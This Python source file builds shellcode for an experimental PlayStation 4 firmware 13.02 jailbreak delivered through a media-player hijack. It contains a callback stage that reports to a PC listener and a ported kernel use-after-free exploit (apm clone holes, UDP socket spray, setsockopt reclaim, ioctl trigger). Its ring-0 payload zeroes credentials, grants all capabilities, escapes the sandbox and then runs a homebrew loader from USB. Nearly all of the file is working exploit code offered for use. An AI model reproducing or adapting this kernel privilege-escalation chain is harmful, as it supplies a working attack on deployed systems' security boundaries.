#!/usr/bin/env python3
"""
shellcode_1302.py -- x86-64 shellcode builders for the 13.02 media-player
test kit.

All shellcode here is PS4 Orbis (FreeBSD) x86-64, position-independent, and
makes only direct syscalls (no libc), so it runs in any process context --
which is exactly what the media-player hijack gives us.

Two builders:

  diag_shellcode(ip, port, spray_base)   STAGE 1 -- proves CODE EXECUTION.
      Small and safe. mmap a scratch page, then TCP-connect to your PC and
      send a 36-byte report: magic, the spray base it was built for, the
      mmap result, and a constant. NO kernel access, NO file writes. If the
      PC listener prints a line, the media player executed our code on the
      13.02 console -- that answers "is my console reachable through the
      media player" with a hard yes.

  final_shellcode(ip, port)              STAGE 2 -- EXPERIMENTAL kernel+HEN.
      Same reporting channel, but EVERY step sends a progress line to the
      PC so you can see exactly how far the console gets:
        S1  work buffer mapped, PC connected
        S2  kpatch blob (bin/patches/1302.bin copied to USB) loaded
        S3  dynlib list read
        S4  UAF trigger sequence run (apm clones -> 126 UDP sockets ->
            setsockopt reclaim -> ioctl fire)
        S5  ring-0 magic observed  <-- kernel code execution
        S6  uid 0                  <-- jailbreak writes landed
        S7  hen.bin read and called <-- done, check the console screen
      The kernel stage is a port of the afterglow exploit (see NOTICE in
      README.md). Whether the afterglow UAF bug exists in the 13.02 kernel
      is [UNKNOWN] -- that IS the experiment. S4/S5 failing is a useful
      result, not a failure of the kit.

Calling convention notes (FreeBSD amd64 / Orbis):
  args: rdi, rsi, rdx, r10, r8, r9; syscall number in rax; `syscall`
  instruction. mmap = 477, setsockopt = 105, socket = 97, open = 5.
"""

import struct
from offsets_1302 import *

SYSCALL = b"\x0f\x05"

MAGIC_DIAG  = 0x3332504d31303332   # "MP132332" -- diag callback marker (LE bytes)
MAGIC_RING0 = 0x3052474e           # bytes "NGR0" -- written BY the ring-0 body
                                   # into userland; seeing it proves kernel exec


def q(v):   return struct.pack("<Q", v & 0xffffffffffffffff)
def d(v):   return struct.pack("<I", v & 0xffffffff)
def imm32(v): return d(v)

# ---- instruction emitters (every one verified against capstone in
#      verify_shellcode.py -- do not hand-edit without re-running it) -----
def mov_rax_imm64(v):  return b"\x48\xb8" + q(v)
def mov_rcx_imm64(v):  return b"\x48\xb9" + q(v)
def mov_rdi_imm64(v):  return b"\x48\xbf" + q(v)
def mov_rsi_imm64(v):  return b"\x48\xbe" + q(v)
def mov_rdx_imm64(v):  return b"\x48\xba" + q(v)
def mov_edx_imm32(v):  return b"\xba" + d(v)
def mov_esi_imm32(v):  return b"\xbe" + d(v)
def mov_edi_imm32(v):  return b"\xbf" + d(v)
def mov_r10d_imm32(v): return b"\x41\xba" + d(v)
def mov_r8d_imm32(v):  return b"\x41\xb8" + d(v)
def syscall_n(n):     return mov_rax_imm64(n) + SYSCALL


def _sockaddr(ip, port):
    p = [int(x) for x in ip.split(".")]
    ip_be = (p[0] << 24) | (p[1] << 16) | (p[2] << 8) | p[3]
    return bytes([16, 2]) + struct.pack(">H", port) + struct.pack(">I", ip_be) + bytes(8)


# ===========================================================================
# STAGE 1 -- code-execution proof (userland only, no kernel, no file I/O)
# ===========================================================================
def diag_shellcode(ip, port, spray_base):
    """
    Sends this 36-byte report to the PC listener:
      [0:8]   MAGIC_DIAG
      [8:16]  spray_base the blob was built for
      [16:24] mmap() result (expected: a valid address, not -1)
      [24:32] 0x1337 constant
      [32:36] zero padding
    Registers: r12 = mmap result, r13d = socket fd.
    """
    sa = _sockaddr(ip, port)
    sc = bytearray()

    # mmap(0, 0x1000, 7, 0x1002, -1, 0) -> r12
    sc += mov_rdi_imm64(0) + mov_rsi_imm64(0x1000)
    sc += mov_edx_imm32(7) + mov_r10d_imm32(0x1002)
    sc += mov_r8d_imm32(0xffffffff)
    sc += b"\x4d\x31\xc9"                       # xor r9, r9
    sc += syscall_n(SYS_MMAP)
    sc += b"\x49\x89\xc4"                       # mov r12, rax

    # socket(2, 1, 0) -> r13d
    sc += mov_edi_imm32(2) + mov_esi_imm32(1) + b"\x48\x31\xd2"
    sc += syscall_n(SYS_SOCKET)
    sc += b"\x41\x89\xc5"                       # mov r13d, eax

    # connect(fd, &sockaddr, 16) -- sockaddr via call/pop
    sc += b"\xe8" + imm32(len(sa))
    sc += sa
    sc += b"\x5e"                               # pop rsi
    sc += b"\x44\x89\xef"                       # mov edi, r13d
    sc += mov_edx_imm32(16)
    sc += syscall_n(SYS_CONNECT)

    # report on the stack
    sc += b"\x48\x83\xec\x30"                   # sub rsp, 0x30
    sc += mov_rax_imm64(MAGIC_DIAG) + b"\x48\x89\x04\x24"        # [rsp]    = magic
    sc += mov_rax_imm64(spray_base) + b"\x48\x89\x44\x24\x08"   # [rsp+8]  = base
    sc += b"\x4c\x89\x64\x24\x10"                                 # [rsp+10] = mmap res
    sc += mov_rax_imm64(0x1337) + b"\x48\x89\x44\x24\x18"       # [rsp+18] = 0x1337
    sc += b"\x48\x31\xc0" + b"\x48\x89\x44\x24\x20"              # [rsp+20] = 0

    # write(fd, rsp, 36)
    sc += b"\x44\x89\xef"                       # mov edi, r13d
    sc += b"\x48\x89\xe6"                       # mov rsi, rsp
    sc += mov_edx_imm32(36)
    sc += syscall_n(SYS_WRITE)

    # close(fd); thr_exit(0)
    sc += b"\x44\x89\xef"
    sc += syscall_n(SYS_CLOSE)
    sc += b"\x31\xff"
    sc += syscall_n(SYS_THR_EXIT)
    return bytes(sc)


# ===========================================================================
# STAGE 2 work buffer layout (shared userland <-> ring-0 body)
# ===========================================================================
WORK_SIZE     = 0x1000
WORK_FAKEOBJ  = 0x040    # fake object; [0] not relied upon (ring0 is patched)
WORK_KPATCH   = 0x080    # userland stores kpatch blob ADDRESS here (0 = none)
WORK_MAGIC    = 0x088    # ring0 writes MAGIC_RING0 here
WORK_SPRAY    = 0x100    # 104-byte setsockopt spray object (fake knote)
WORK_FAKEOPS  = 0x180    # fake fileops; fo_ioctl at +0x18 = ring0 body
WORK_STRS     = 0x200    # string area (apm@0x200, kpatch@0x210, hen@0x230..0x242)
WORK_MSGBUF   = 0x260    # progress message buffer (128 bytes, 0x260..0x2e0)
WORK_APMFDS   = 0x2e0    # int32[20] held apm clone fds (0x2e0..0x330)
WORK_SOCKFDS  = 0x330    # int32[126] udp socket fds (0x330..0x528)
WORK_RING0    = 0x600    # the ring-0 body itself (277 bytes)
WORK_KPATCHBUF = 0xa00   # the 1302.bin blob (314 bytes)
WORK_HENBUF   = 0xc00    # scratch (dynlib count-out)
WORK_IOBUF    = 0xd00    # scratch (ioctl arg buffer)


# ===========================================================================
# ring-0 body
# ===========================================================================
def build_ring0_body():
    """
    Runs in kernel context (PS4 has SMEP disabled, so the kernel can execute
    this userland buffer directly -- the foundation of the afterglow
    technique). Needs NO incoming arguments: userland patches the work-buffer
    address into the `movabs r13` below (see RING0_WORKPTR_OFF).

    1. kbase = scan down from rdmsr(LSTAR) for the ELF header. Offset-free.
    2. call the 1302.bin kpatch blob if userland loaded one. The blob is
       position-independent and [HW-PROVEN] rc0 on 13.02 hardware.
    3. jailbreak writes, the exact sequence from js/afterglow.js's sandbox
       escape, using the 13.02 [MEASURED] offsets from offsets_1302.py.
       (prison0/rootvnode slots hold POINTERS -- both are dereferenced.)
    4. store MAGIC_RING0 into the work buffer and return 0.
    """
    sc = bytearray()
    sc += b"\x41\x54\x41\x55\x41\x56\x41\x57\x53"   # push r12,r13,r14,r15,rbx

    # movabs r13, <work buffer -- patched by userland>
    assert len(sc) == 9
    sc += b"\x49\xbd" + q(0x1122334455667788)        # movabs r13, imm64
    RING0_WORKPTR_OFF = 11                           # imm64 starts at body+11

    # 1. kbase: rdmsr(0xc0000082) = LSTAR, page-align, scan down for \x7fELF
    sc += b"\xb9\x82\x00\x00\xc0"                    # mov ecx, 0xc0000082
    sc += b"\x0f\x32"                                # rdmsr
    sc += b"\x48\xc1\xe2\x20"                         # shl rdx, 32
    sc += b"\x89\xc0"                                # mov eax, eax
    sc += b"\x48\x09\xc2"                            # or rdx, rax
    sc += b"\x48\x81\xe2\x00\xf0\xff\xff"             # and rdx, ~0xfff
    loop_off = len(sc)
    sc += b"\x81\x3a\x7f\x45\x4c\x46"                # cmp dword [rdx], 0x464c457f
    sc += b"\x74\x09"                                # je +9 (skip sub AND jmp-back)
    sc += b"\x48\x81\xea\x00\x10\x00\x00"            # sub rdx, 0x1000
    sc += b"\xeb" + bytes([(loop_off - (len(sc) + 2)) & 0xff])   # jmp loop
    sc += b"\x49\x89\xd4"                            # mov r12, rdx (kbase)

    # 2. call kpatch blob if userland loaded one
    sc += b"\x49\x8b\x85" + d(WORK_KPATCH)            # mov rax, [r13+WORK_KPATCH]
    sc += b"\x48\x85\xc0"                            # test rax, rax
    sc += b"\x74\x02"                                # jz +2
    sc += b"\xff\xd0"                                # call rax

    # 3. jailbreak writes (afterglow sequence, 13.02 measured offsets)
    sc += b"\x65\x48\x8b\x04\x25\x00\x00\x00\x00"    # mov rax, gs:[0] (curthread)
    sc += b"\x4c\x8b\x70" + bytes([THREAD_PROC])      # mov r14, [rax+0x08] (proc)
    sc += b"\x4d\x89\xf7"                            # mov r15, r14 (keep proc)
    sc += b"\x4d\x8b\x76" + bytes([PROC_UCRED])       # mov r14, [r14+0x40] (ucred)
    sc += b"\x49\x8b\x5f" + bytes([PROC_FDT])         # mov rbx, [r15+0x48] (fdt)
    for off in UCRED_UID_OFFS:
        sc += b"\x41\xc7\x46" + bytes([off]) + d(0)   # mov dword [r14+off], 0
    sc += b"\x41\xc7\x46" + bytes([UCRED_NGROUPS]) + d(1)   # cr_ngroups = 1
    sc += b"\x49\x8b\x84\x24" + d(K_PRISON0)          # mov rax, [r12+K_PRISON0] (DEREF)
    sc += b"\x49\x89\x46" + bytes([UCRED_PRISON])     # mov [r14+0x30], rax
    for i in range(16):
        sc += b"\x41\xc6\x46" + bytes([UCRED_CAPS + i, 0xff])  # cr_caps = ff*16
    sc += b"\x49\x8b\x84\x24" + d(K_ROOTVNODE)        # mov rax, [r12+K_ROOTVNODE] (DEREF)
    sc += b"\x48\x89\x43" + bytes([FDT_RDIR])         # mov [rbx+0x10], rax
    sc += b"\x48\x89\x43" + bytes([FDT_JDIR])         # mov [rbx+0x18], rax

    # 4. magic + return 0
    sc += mov_rax_imm64(MAGIC_RING0)
    sc += b"\x49\x89\x85" + d(WORK_MAGIC)            # mov [r13+WORK_MAGIC], rax
    sc += b"\x31\xc0"                                # xor eax, eax
    sc += b"\x5b\x41\x5f\x41\x5e\x41\x5d\x41\x5c"   # pop rbx,r15,r14,r13,r12
    sc += b"\xc3"                                    # ret
    return bytes(sc), RING0_WORKPTR_OFF


# ===========================================================================
# STAGE 2 -- full userland chain, instrumented (EXPERIMENTAL)
# ===========================================================================
def final_shellcode(ip, port):
    """
    Full stage-2 chain. Register plan:
      r12  work buffer (RWX, WORK_SIZE)
      r13d TCP socket to the PC listener
      r14/r15 scratch
    Every step writes one line to the PC so the run is fully observable.
    """
    sa = _sockaddr(ip, port)
    ring0, ring0_wp_off = build_ring0_body()
    sc = bytearray()

    def rep(msg: bytes):
        """write(r13d, msg via WORK_MSGBUF, len) -- self-contained."""
        out = bytearray()
        for i in range(0, len(msg), 8):
            out += mov_rax_imm64(int.from_bytes(msg[i:i+8].ljust(8, b"\x00"), "little"))
            out += b"\x49\x89\x84\x24" + d(WORK_MSGBUF + i)   # mov [r12+..], rax
        out += b"\x44\x89\xef"                                # mov edi, r13d
        out += b"\x4c\x89\xe6"                                # mov rsi, r12
        out += b"\x48\x81\xc6" + d(WORK_MSGBUF)                # add rsi, WORK_MSGBUF
        out += mov_edx_imm32(len(msg))
        out += syscall_n(SYS_WRITE)
        return out

    # ---- S1: work buffer + PC connection ----
    sc += mov_rdi_imm64(0) + mov_rsi_imm64(WORK_SIZE)
    sc += mov_edx_imm32(7) + mov_r10d_imm32(0x1002) + mov_r8d_imm32(0xffffffff)
    sc += b"\x4d\x31\xc9"
    sc += syscall_n(SYS_MMAP)
    sc += b"\x49\x89\xc4"                        # r12 = work buffer
    sc += mov_edi_imm32(2) + mov_esi_imm32(1) + b"\x48\x31\xd2"
    sc += syscall_n(SYS_SOCKET)
    sc += b"\x41\x89\xc5"                        # r13d = socket fd
    sc += b"\xe8" + imm32(len(sa))
    sc += sa
    sc += b"\x5e"
    sc += b"\x44\x89\xef" + mov_edx_imm32(16)
    sc += syscall_n(SYS_CONNECT)
    sc += rep(b"S1: workbuf ok\n")

    # ---- strings into work buffer (WORK_STRS area) ----
    strs = {
        "apm":  (WORK_STRS + 0x00, b"/dev/apm\x00"),
        "kp":   (WORK_STRS + 0x10, b"/mnt/usb0/kpatch.bin\x00"),
        "hen":  (WORK_STRS + 0x30, b"/mnt/usb0/hen.bin\x00"),
    }
    for _, (addr, s) in strs.items():
        for i in range(0, len(s), 8):
            sc += mov_rax_imm64(int.from_bytes(s[i:i+8].ljust(8, b"\x00"), "little"))
            sc += b"\x49\x89\x84\x24" + d(addr + i)    # mov [r12+addr+i], rax

    # ---- install ring-0 body (with patched workptr) into WORK_RING0 ----
    body = bytearray(ring0)
    body[ring0_wp_off:ring0_wp_off + 8] = q(0)          # patched at runtime
    for i in range(0, len(body), 8):
        sc += mov_rax_imm64(int.from_bytes(body[i:i+8].ljust(8, b"\x00"), "little"))
        sc += b"\x49\x89\x84\x24" + d(WORK_RING0 + i)
    # patch the movabs imm64 with the REAL r12: store r12 at WORK_RING0+wp_off
    sc += b"\x4c\x89\xe0"                               # mov rax, r12
    sc += b"\x49\x89\x84\x24" + d(WORK_RING0 + ring0_wp_off)
    # fake fileops: fo_ioctl (+0x18) = r12+WORK_RING0
    sc += b"\x4c\x89\xe0"
    sc += b"\x48\x05" + d(WORK_RING0)                   # add rax, WORK_RING0
    sc += b"\x49\x89\x84\x24" + d(WORK_FAKEOPS + 0x18)
    # spray object: 104 zero bytes, then kn_fop (+0x38) = r12+WORK_FAKEOPS
    sc += b"\x4c\x89\xe7"
    sc += b"\x48\x81\xc7" + d(WORK_SPRAY)
    sc += b"\x31\xc0"
    sc += b"\x48\xc7\xc1\x0d\x00\x00\x00"               # mov rcx, 13
    sc += b"\xf3\x48\xab"                               # rep stosq
    sc += b"\x4c\x89\xe0"
    sc += b"\x48\x05" + d(WORK_FAKEOPS)
    sc += b"\x49\x89\x84\x24" + d(WORK_SPRAY + 0x38)
    sc += rep(b"S2: buffers armed\n")

    # ---- load kpatch blob from USB into WORK_KPATCHBUF ----
    sc += b"\x4c\x89\xe7"
    sc += b"\x48\x81\xc7" + d(WORK_STRS + 0x10)          # rdi = &"kpatch path"
    sc += b"\x48\x31\xf6\x48\x31\xd2"                    # rsi=0 (O_RDONLY), rdx=0
    sc += syscall_n(SYS_OPEN)
    sc += b"\x41\x89\xc6"                               # r14d = fd
    sc += b"\x4c\x89\xe6"                               # mov rsi, r12
    sc += b"\x48\x81\xc6" + d(WORK_KPATCHBUF)            # add rsi, WORK_KPATCHBUF
    sc += b"\x44\x89\xf7"                               # mov edi, r14d
    sc += mov_edx_imm32(512)
    sc += syscall_n(SYS_READ)
    # if read returned > 0, store blob address at WORK_KPATCH
    sc += b"\x48\x85\xc0"                               # test rax, rax
    sc += b"\x7e\x11"                                   # jle +17 (skip the store)
    sc += b"\x4c\x89\xe0"                               # mov rax, r12
    sc += b"\x48\x05" + d(WORK_KPATCHBUF)               # add rax, WORK_KPATCHBUF
    sc += b"\x49\x89\x84\x24" + d(WORK_KPATCH)           # mov [r12+WORK_KPATCH], rax
    sc += rep(b"S2b: kpatch.bin loaded from usb\n")

    # ---- S3: dynlib list (informational) ----
    sc += b"\x4c\x89\xe7"
    sc += b"\x48\x81\xc7" + d(WORK_MSGBUF + 0x40)        # handles array
    sc += mov_esi_imm32(64)
    sc += b"\x4c\x89\xe2"
    sc += b"\x48\x81\xc2" + d(WORK_HENBUF)               # count out
    sc += syscall_n(SYS_DYNLIB_GET_LIST)
    sc += rep(b"S3: dynlib list ok\n")

    # ---- S4: the afterglow-style UAF trigger (EXPERIMENTAL) ----
    sc += rep(b"S4: uaf trigger starting\n")

    # S4a: hold 20 /dev/apm clones, fds -> WORK_APMFDS[i]
    sc += b"\x4d\x31\xf6"                               # r14 = i = 0
    loop_a = len(sc)
    sc += b"\x4c\x89\xe7"
    sc += b"\x48\x81\xc7" + d(WORK_STRS + 0x00)          # rdi = &"/dev/apm"
    sc += b"\x48\x31\xf6\x48\x31\xd2"
    sc += syscall_n(SYS_OPEN)
    sc += b"\x43\x89\x84\xb4" + d(WORK_APMFDS)           # mov [r12+r14*4+..], eax
    sc += b"\x49\xff\xc6"                               # inc r14
    sc += b"\x49\x83\xfe" + bytes([UAF_APM_CLONES])     # cmp r14, 20
    sc += b"\x7c" + bytes([(loop_a - (len(sc) + 2)) & 0xff])  # jl loop_a
    sc += rep(b"S4a: apm clones held\n")

    # S4b: pin to cpu0 (best effort; FreeBSD cpuset_setaffinity(0, 8, &mask))
    sc += b"\x31\xff"                                   # xor edi, edi
    sc += b"\x4c\x89\xe6"
    sc += b"\x48\x81\xc6" + d(WORK_MSGBUF + 0x60)        # rsi = &mask
    sc += mov_rax_imm64(1)
    sc += b"\x48\x89\x06"                               # mov [rsi], rax
    sc += mov_edx_imm32(8)
    sc += syscall_n(SYS_CPUSET_SETAFFINITY)
    sc += rep(b"S4b: cpu pin attempted\n")

    # S4c: 126 UDP sockets, fds -> WORK_SOCKFDS[i]
    sc += b"\x4d\x31\xf6"
    loop_c = len(sc)
    sc += mov_edi_imm32(2) + mov_esi_imm32(2) + b"\x48\x31\xd2"
    sc += syscall_n(SYS_SOCKET)
    sc += b"\x43\x89\x84\xb4" + d(WORK_SOCKFDS)          # mov [r12+r14*4+..], eax
    sc += b"\x49\xff\xc6"
    sc += b"\x49\x83\xfe" + bytes([UAF_SPRAYS])
    sc += b"\x7c" + bytes([(loop_c - (len(sc) + 2)) & 0xff])
    sc += rep(b"S4c: 126 udp sockets open\n")

    # S4d: close the LAST apm clone (frees its 128-zone allocation = hole),
    # then setsockopt(sock, 17, 128, &spray, 104) x126 to reclaim the hole
    sc += b"\x41\x8b\xbc\x24" + d(WORK_APMFDS + 4 * (UAF_APM_CLONES - 1))  # mov edi,[r12+..]
    sc += syscall_n(SYS_CLOSE)
    sc += b"\x4d\x31\xf6"                               # r14 = i = 0
    loop_d = len(sc)
    sc += b"\x43\x8b\xbc\xb4" + d(WORK_SOCKFDS)          # mov edi, [r12+r14*4+..]
    sc += mov_esi_imm32(17)                            # SOL_SOCKET
    sc += mov_edx_imm32(128)                           # SO_ spray optname
    sc += b"\x4c\x89\xe1"                               # mov rcx, r12
    sc += b"\x48\x81\xc1" + d(WORK_SPRAY)               # add rcx, WORK_SPRAY
    sc += mov_r8d_imm32(UAF_OBJECT)                    # r8d = 104
    sc += syscall_n(SYS_SETSOCKOPT)
    sc += b"\x49\xff\xc6"
    sc += b"\x49\x83\xfe" + bytes([UAF_SPRAYS])
    sc += b"\x7c" + bytes([(loop_d - (len(sc) + 2)) & 0xff])
    sc += rep(b"S4d: hole freed + reclaim sprayed\n")

    # S4e: fire ioctl(first apm clone fd, 0xc0610001, buf) -- if the reclaim
    # won the hole, fo_ioctl now points at the ring-0 body -> kernel runs it.
    sc += b"\x41\x8b\xbc\x24" + d(WORK_APMFDS)          # mov edi, [r12+WORK_APMFDS]
    sc += b"\xbe\x01\x00\x61\xc0"                       # mov esi, 0xc0610001
    sc += b"\x4c\x89\xe2"
    sc += b"\x48\x81\xc2" + d(WORK_IOBUF)               # rdx = buf
    sc += syscall_n(SYS_IOCTL)
    sc += rep(b"S4e: trigger fired, survived\n")

    # ---- S5: did ring 0 run? report magic value + verdict ----
    # NOTE: the verdict reports are ~100+ bytes, so short rel8 jumps would
    # overflow -- use NEAR jumps (rel32) here and in S6.
    sc += mov_rax_imm64(MAGIC_RING0)
    sc += b"\x49\x8b\x8c\x24" + d(WORK_MAGIC)           # mov rcx, [r12+WORK_MAGIC]
    sc += b"\x48\x39\xc1"                               # cmp rcx, rax
    je_pos = len(sc); sc += b"\x0f\x84" + d(0)          # je NEAR yes (patched)
    sc += rep(b"S5: no ring0 magic - uaf did not fire\n")
    jmp_pos = len(sc); sc += b"\xe9" + d(0)             # jmp NEAR end (patched)
    yes_pos = len(sc)
    sc += rep(b"S5: RING0 MAGIC SEEN - kernel code exec!\n")
    end_pos = len(sc)
    sc[je_pos + 2:je_pos + 6] = d(yes_pos - (je_pos + 6))
    sc[jmp_pos + 1:jmp_pos + 5] = d(end_pos - (jmp_pos + 5))

    # ---- S6: getuid -> 0? report value + verdict ----
    sc += syscall_n(SYS_GETUID)
    sc += b"\x49\x89\x84\x24" + d(WORK_MSGBUF + 0x70)   # store uid (for debugging)
    sc += b"\x48\x85\xc0"                               # test rax, rax
    je2 = len(sc); sc += b"\x0f\x84" + d(0)             # je NEAR root (patched)
    sc += rep(b"S6: still not root\n")
    jmp2 = len(sc); sc += b"\xe9" + d(0)                # jmp NEAR end (patched)
    root_pos = len(sc)
    sc += rep(b"S6: uid 0 - jailbreak landed\n")
    end2 = len(sc)
    sc[je2 + 2:je2 + 6] = d(root_pos - (je2 + 6))
    sc[jmp2 + 1:jmp2 + 5] = d(end2 - (jmp2 + 5))

    # ---- S7: read hen.bin from USB, call its entry ----
    sc += b"\x4c\x89\xe7"
    sc += b"\x48\x81\xc7" + d(WORK_STRS + 0x30)          # rdi = &"hen path"
    sc += b"\x48\x31\xf6\x48\x31\xd2"
    sc += syscall_n(SYS_OPEN)
    sc += b"\x41\x89\xc6"                               # r14d = fd
    sc += mov_rdi_imm64(HEN_LOAD_ADDR) + mov_rsi_imm64(0x80000)
    sc += mov_edx_imm32(7) + mov_r10d_imm32(0x1012)     # FIXED|PRIVATE|ANON
    sc += mov_r8d_imm32(0xffffffff)
    sc += b"\x4d\x31\xc9"
    sc += syscall_n(SYS_MMAP)
    sc += b"\x49\x89\xc7"                               # r15 = hen addr
    sc += b"\x44\x89\xf7"                               # mov edi, r14d
    sc += b"\x4c\x89\xfe"                               # mov rsi, r15
    sc += mov_edx_imm32(0x80000)
    sc += syscall_n(SYS_READ)
    sc += rep(b"S7: hen.bin read, calling entry\n")
    # entry = addr + 5 + rel32, where first byte is e9 (jmp rel32)
    sc += b"\x41\x80\x3f\xe9"                           # cmp byte [r15], 0xe9
    sc += b"\x75\x0b"                                   # jne +11 (entry = addr+0)
    sc += b"\x41\x8b\x5f\x01"                           # mov ebx, [r15+1]
    sc += b"\x49\x01\xdf"                               # add r15, rbx
    sc += b"\x49\x83\xc7\x05"                           # add r15, 5
    sc += b"\x41\xff\xd7"                               # call r15  --> HEN runs
    sc += rep(b"S8: hen returned - check the console screen\n")
    sc += b"\x31\xff"
    sc += syscall_n(SYS_THR_EXIT)
    return bytes(sc)
